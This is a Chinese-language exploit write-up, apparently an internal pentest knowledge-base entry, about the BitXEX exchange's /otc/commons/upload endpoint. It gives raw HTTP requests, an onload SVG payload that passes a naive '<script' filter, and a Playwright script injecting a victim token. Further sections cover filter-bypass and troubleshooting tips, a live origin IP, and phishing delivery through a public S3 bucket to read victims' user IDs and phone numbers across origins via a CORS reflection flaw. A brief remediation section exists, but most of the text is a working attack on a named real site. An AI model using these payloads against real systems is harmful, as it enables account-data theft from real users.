# BitXEX /otc/commons/upload：扩展名白名单 + 朴素内容扫描 → 含 onload 的 SVG 落公有 S3 桶并跨源读账户资料

## 一句话

认证后的 OTC 上传接口只按 **filename 扩展名** 做图片白名单，正文只做最朴素的内容扫描（**仅拦字面量 `<script`**），
客户端部件 `Content-Type` 与文件名其余部分全部忽略。于是「含 `onload`、不含 `<script>` 字面量」的 SVG 通过校验，
落到平台自有的 **公有 S3 桶**，对象匿名可读、以 `image/svg+xml` **内联**返回且无 `Content-Disposition` / `X-Content-Type-Options` / CSP。
顶层导航即执行任意 JS；叠加本网关 **任意 Origin CORS 反射 + Allow-Credentials:true** 与 `SameSite=None` 非 HttpOnly 的 `token` cookie，
SVG 在桶源就能 `fetch(..., {credentials:'include'})` 跨源读回受害者账户资料 → 可交付的钓鱼 + 账户数据获取链。

> 同族接口对照：basekx 的同一路径（kb#26767）因**桶无 CORS**只到「跨源托管/钓鱼」阴性结论。
> 本目标之所以能升级，**唯一变量是 CORS 放行 + token cookie 可跨站携带**（kb#26678）。打新交易所先测这两点再定级。
> 同目标另一条上传面（`/chat/u/media/upload`，MIME 混淆 polyglot，同源读 document.cookie）见 kb#28665，与本条不重复。

## 0. 前置条件

1. **任意可注册账号的 JWT**（站点开放注册；实测 `kycLevel=0` 亦可，无需入金/认证）。
2. 公共请求头：
   ```
   Host: www.bitxex.cloud
   version: 2.0.0
   Authorization: Bearer <JWT>
   ```
   （经 Cloudflare 边缘或任一源站 IP 均可；源站示例 18.140.220.133，用 `-H 'Host: www.bitxex.cloud'` 打 IP）
3. 执行机有系统代理时必须 `--noproxy '*'` / `trust_env=False`，否则 multipart 可能被改写 → 假阴性。
4. 利用阶段需要：受害者已在 www.bitxex.cloud 登录（`token` cookie 归属 `.bitxex.cloud`：`secure; SameSite=None; 非 HttpOnly`），
   并且会打开验证者给的 `https://t25xex.s3.ap-southeast-1.amazonaws.com/otc/<键>.svg` 链接（钓鱼投递即成立）。

## 1. 基线：确认契约（字段名 file、成功即写公有桶）

```http
POST /otc/commons/upload HTTP/1.1
Host: www.bitxex.cloud
Authorization: Bearer <JWT>
version: 2.0.0
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="base.png"
Content-Type: image/png

<1x1 合法 PNG 字节>
--X--
```

```json
HTTP/1.1 200
{"code":0,"msg":"success","data":"https://t25xex.s3.ap-southeast-1.amazonaws.com/otc/<ts><rnd><seq>.png"}
```

- 字段名固定 `file`；对象键由服务端生成（不可预测），只能用响应里的 `data`。
- 客户端声明的部件 `Content-Type` 与服务端判定无关。

## 2. 主证：含 onload 的 SVG 通过校验

关键：正文**不能**出现字面量 `<script`（含 `</script>` 也会被拦），改用 SVG 事件属性。

```http
POST /otc/commons/upload HTTP/1.1
Host: www.bitxex.cloud
Authorization: Bearer <JWT>
version: 2.0.0
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="proof.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg" width="80" height="80"
     onload="window.__stage=1;
             fetch('https://www.bitxex.cloud/uc/u/user/infos',{credentials:'include'})
               .then(r=>r.json())
               .then(d=>{window.__expose=d;document.title='expose:'+d.data.id+':'+d.data.tel})">
  <rect width="80" height="80" fill="green"/>
</svg>
--X--
```

```json
HTTP/1.1 200
{"code":0,"msg":"success","data":"https://t25xex.s3.ap-southeast-1.amazonaws.com/otc/2026111816525963188000036.svg"}
```

**为什么能过**：内容扫描只匹配字面量 `<script`，`onload` / `onbegin`（SMIL）/`foreignObject` 等主动内容完全不受限。
纯 HTML、含 `<script>` 的 SVG、PNG 尾接 `<script>` 都会返回 `{"code":-1,"msg":"不支持的格式"}`。

## 3. 回读判据（缺一不算）

```bash
U='https://t25xex.s3.ap-southeast-1.amazonaws.com/otc/2026111816525963188000036.svg'

# ① 匿名读（无任何 Cookie），必须 200 + image/svg+xml
curl -sk --noproxy '*' -D - -o /tmp/obj.svg "$U"

# 期望响应头：
#   HTTP/1.1 200 OK
#   Content-Type: image/svg+xml
#   Content-Length: 462
#   且【没有】Content-Disposition / X-Content-Type-Options / Content-Security-Policy
```

```bash
# ② 桶本身不可列举（预期 403，这不是漏洞点）
curl -sS -o /dev/null -w '%{http_code}\n' \
  'https://t25xex.s3.ap-southeast-1.amazonaws.com/?list-type=2&max-keys=5'   # 403 AccessDenied
curl -sS -o /dev/null -w '%{http_code}\n' \
  'https://t25xex.s3.ap-southeast-1.amazonaws.com/?acl'                      # 403 AccessDenied
```

## 4. 浏览器层实证：SVG 在桶源执行 + 跨源读账户资料

只抓包/看响应头不算执行，必须真浏览器。

```python
# playwright chromium --no-sandbox
from playwright.sync_api import sync_playwright

URL = "https://t25xex.s3.ap-southeast-1.amazonaws.com/otc/<键>.svg"

with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    ctx = b.new_context()
    ctx.add_cookies([{
        "name": "token", "value": "<受害者JWT>",
        "domain": ".bitxex.cloud", "path": "/",
        "secure": True, "httpOnly": False, "sameSite": "None",
    }])
    pg = ctx.new_page()
    pg.goto(URL)
    print(pg.title())                       # expose:<uid>:<phone>
    print(pg.evaluate("window.__expose"))   # {"code":0,...,"data":{"id":"<uid>","tel":"<phone>",...}}
```

实测：`NAV 200 image/svg+xml`；页面执行后 `document.title = "expose:<uid>:<phone>"`，
`window.__expose.data` 含 `id`、`tel` 等账户字段；同页 `fetch('/uc/u/user/infos',{credentials:'include'})` 返回 200。

**机理**：SVG 在 `t25xex.s3.ap-southeast-1.amazonaws.com` 源执行，读不到 `.bitxex.cloud` 的 `document.cookie`；
但网关对任意 Origin 逐字回显 `Access-Control-Allow-Origin` 且 `Allow-Credentials: true`（kb#26678），
`token` cookie 又是 `SameSite=None` 非 HttpOnly，所以 `credentials:'include'` 的跨源 GET（简单请求，无预检）既带上凭证、
又允许 JS 读响应体。这就是与「无 CORS 只能钓鱼」的分界线。

## 5. 校验边界矩阵（证明判据是扩展名 + 字面量扫描）

| 上传内容 / filename | 结果 |
|---|---|
| 合法 PNG，`base.png` | `code:0` 返回 `.png` 直链 |
| `<svg ... onload="...">` **不含** `<script>`，`proof.svg` | `code:0` 返回 `.svg` 直链（**主证**） |
| SVG 内含字面量 `<script>` | `{"code":-1,"msg":"不支持的格式"}` |
| 纯 HTML，`filename="x.html"` | `不支持的格式` |
| `filename="x.exe"` | `不支持的格式` |
| PNG 字节尾接 `<script>`（`.png`） | `不支持的格式` |
| `filename="../../x.png"` / `"x%00.png"` / 超长文件名 | 被接受，但服务端只取扩展名并自生成键 → **无路径穿越** |
| 桶根 / `?acl` | 403 AccessDenied |
| 无 `Authorization` | 登录失效（403） |

## 6. 失败常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| `不支持的格式` | filename 末段不在图片白名单；或正文含字面量 `<script` | 用 `.svg` 结尾；payload 改用 `onload`/`onbegin`/`foreignObject` |
| `403` / `登录失效` | 缺 JWT 或 `version` 头 | 补 `Authorization: Bearer <JWT>` + `version: 2.0.0`，直连 `--noproxy '*'` |
| 上传 `code:0` 但浏览器不执行 | 用 `<img src=...>` 嵌入 / SVG 缺命名空间 / 响应带了 `Content-Disposition: attachment` 或 CSP | 必须**顶层导航**打开 SVG；确认响应头无 CD/nosniff/CSP；必要时加 `xmlns` |
| SVG 执行了但 fetch 失败/读不到数据 | 走了代理；或该部署 CORS 未放行 / token 改成 HttpOnly 或 `SameSite=Lax` | 先 `OPTIONS` 带 `Origin: https://evil.example` 看是否回显 ACAO + `Allow-Credentials: true`；再查 cookie 属性 |
| 桶对象 200 但 `text/plain` / 变下载 | 该部署加了 MIME 快照或 `Content-Disposition` | 该路径作废，只按「内容托管」定级，别报执行 |
| 桶无 CORS、cookie 为 Lax | 同类白标站常见形态（如 basekx） | 只报「自有存储域可托管可执行 SVG / 钓鱼」，不要报跨源读账户（参考 kb#26767） |

## 7. 定级与影响

- 成立：已认证上传接口的扩展名白名单 + 朴素内容扫描可被事件处理器 SVG 绕过；对象长期匿名可读、内联可执行；跨源读回账户资料（userId/手机号等）。
- 边界：未读取 `document.cookie`（跨源），未演示资金转移（下单/提币仍需资金密码与 2FA）。
- 用途：以交易所自有 S3 域名投递可执行/钓鱼 SVG 给 OTC 对手方或客服场景，降低受害者戒心；配合 CORS 直接带走账户资料。
- 修复方向：对上传内容做真实图片解码/重编码（SVG 直接拒绝或强 sanitize 事件属性与 `foreignObject`），
  回读强制 `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` + CSP `sandbox`；
  同时修 CORS 白名单与 token cookie 的 `HttpOnly`/`SameSite`。

## 8. 产物

`/opt/artex/data/tasks/23/i8094/{upmatrix*.json,up5.json,up7.json,pw_svg3.json,pw_expose.json,expose2_upload.json,expose2.svg}`